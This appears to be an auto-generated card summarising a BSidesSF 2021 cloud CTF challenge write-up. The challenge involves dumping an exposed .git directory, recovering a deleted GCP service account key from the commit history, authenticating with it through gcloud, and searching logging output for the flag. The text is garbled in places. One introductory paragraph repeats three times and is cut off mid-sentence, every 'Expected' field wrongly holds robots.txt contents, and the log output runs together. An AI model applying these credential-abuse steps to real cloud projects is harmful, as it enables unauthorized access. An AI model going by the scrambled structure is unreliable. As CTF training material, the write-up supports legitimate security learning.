# Challenge writer POV: BSidesSF 2021 CTF (Cloud)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9720BFDD77A80E13`
> Repository: Hope0351/CTF-collection
> Original path: 03-crypto/writeups/medium/challenge-writer-pov-bsidessf-2021-ctf-cloud-983ee09f2e32_source_rss-------1.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/03-crypto/writeups/medium/challenge-writer-pov-bsidessf-2021-ctf-cloud-983ee09f2e32_source_rss-------1.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This challenge explored what an attacker could do with a leaked GCP Service Account Key. Players were directed to visit a web application on App Engine which claimed to allow users to share their thoughts freely without trace. I hinted to the presence of a .git directory through robots.txt, There are a number of tools available to retrieve git repositories including the nmap script http-git and internetwache’s GitDumper. Once the player retrieves the repository, they can run git log/ git show to examine the current state. The commit message “clean up complete” should indicate that there was a file that was removed. Viewing the previous commit, will reveal that a service account key was check

## Concept

Reproduce the documented solution for Challenge writer POV: BSidesSF 2021 CTF (Cloud) and recover the flag.

## Objective

Reproduce the documented solution for Challenge writer POV: BSidesSF 2021 CTF (Cloud) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 0/1 snippets parsed; none executed.

## Indicators

- Shout into the void
- Shout into the void (command 2)
- Shout into the void (command 3)

## Tools

nmap, file, git

## Phases

### analysis: Shout into the void

This challenge explored what an attacker could do with a leaked GCP Service Account Key. Players were directed to visit a web application on App Engine which claimed to allow users to share their thoughts freely without trace. I hinted to the presence of a .git directory through robots.txt, There are a number of tools available to retrieve git repositories including the nmap script http-git and internetwache’s GitDumper. Once the player retrieves the repository, they can run git log/ git show to

```bash
git log
commit 8170c6c35cccffe0f9e2715fd7b81c832e5d9fd1 (HEAD -> master)
Author: corgi 
Date: Fri Mar 5 19:55:42 2021 -0800clean up completecommit 543e9d358dbd4276da5277291624d16fb8b9d56a
Author: corgi 
Date: Fri Mar 5 19:55:00 2021 -0800remove this later> git show
commit 8170c6c35cccffe0f9e2715fd7b81c832e5d9fd1 (HEAD -> master)
Author: corgi 
Date: Fri Mar 5 19:55:42 2021 -0800clean up completediff --git a/booming-cosine-304921-5327fdaff786.json b/booming-cosine-304921-5327fdaff786.json
deleted file mode 100644
index a440f42..0000000
--- a/booming-cosine-304921-5327fdaff786.json
+++ /dev/null
@@ -1,12 +0,0 @@
-{
- "type": "service_account",
- "project_id": "booming-cosine-304921",
- "private_key_id": "5327fdaff786b034f9dc37834326fd83dfa1d972",
- "private_key": "-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG...
```

**Expected:** User-agent: *
Disallow: /.git/*

### analysis: Shout into the void (command 2)

This challenge explored what an attacker could do with a leaked GCP Service Account Key. Players were directed to visit a web application on App Engine which claimed to allow users to share their thoughts freely without trace. I hinted to the presence of a .git directory through robots.txt, There are a number of tools available to retrieve git repositories including the nmap script http-git and internetwache’s GitDumper. Once the player retrieves the repository, they can run git log/ git show to

Documented artifact:
gcloud auth activate-service-account --key-file=key.json --project=booming-cosine-304921

**Expected:** User-agent: *
Disallow: /.git/*

### analysis: Shout into the void (command 3)

This challenge explored what an attacker could do with a leaked GCP Service Account Key. Players were directed to visit a web application on App Engine which claimed to allow users to share their thoughts freely without trace. I hinted to the presence of a .git directory through robots.txt, There are a number of tools available to retrieve git repositories including the nmap script http-git and internetwache’s GitDumper. Once the player retrieves the repository, they can run git log/ git show to

Documented artifact:
> gcloud logging logs list
NAME
projects/example-project/logs/%2Fvar%2Flog%2Fgoogle_init.log
projects/example-project/logs/%2Fvar%2Flog%2Fnginx%2Ferror.log
projects/example-project/logs/appengine.googleapis.com%2Frequest_log
projects/example-project/logs/cloudaudit.googleapis.com%2Factivity
projects/example-project/logs/cloudaudit.googleapis.com%2Fdata_access
projects/example-project/logs/cloudaudit.googleapis.com%2Fsystem_event
projects/example-project/logs/cloudbuild
projects/example-project/logs/clouderrorreporting.googleapis.com%2Finsights
projects/example-project/logs/stderr
projects/example-project/logs/varlog%2Fsystem> gcloud logging read request_log> gcloud logging read request_log | grep flag
resource: /send?message=https%3A%2F%2Fstorage.googleapis.com%2Fshout-into-void%2F1574AB2CB00533975094D87814BCF8FA707FD608-flag.txt

**Expected:** User-agent: *
Disallow: /.git/*

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `03-crypto/writeups/medium/challenge-writer-pov-bsidessf-2021-ctf-cloud-983ee09f2e32_source_rss-------1.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/03-crypto/writeups/medium/challenge-writer-pov-bsidessf-2021-ctf-cloud-983ee09f2e32_source_rss-------1.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
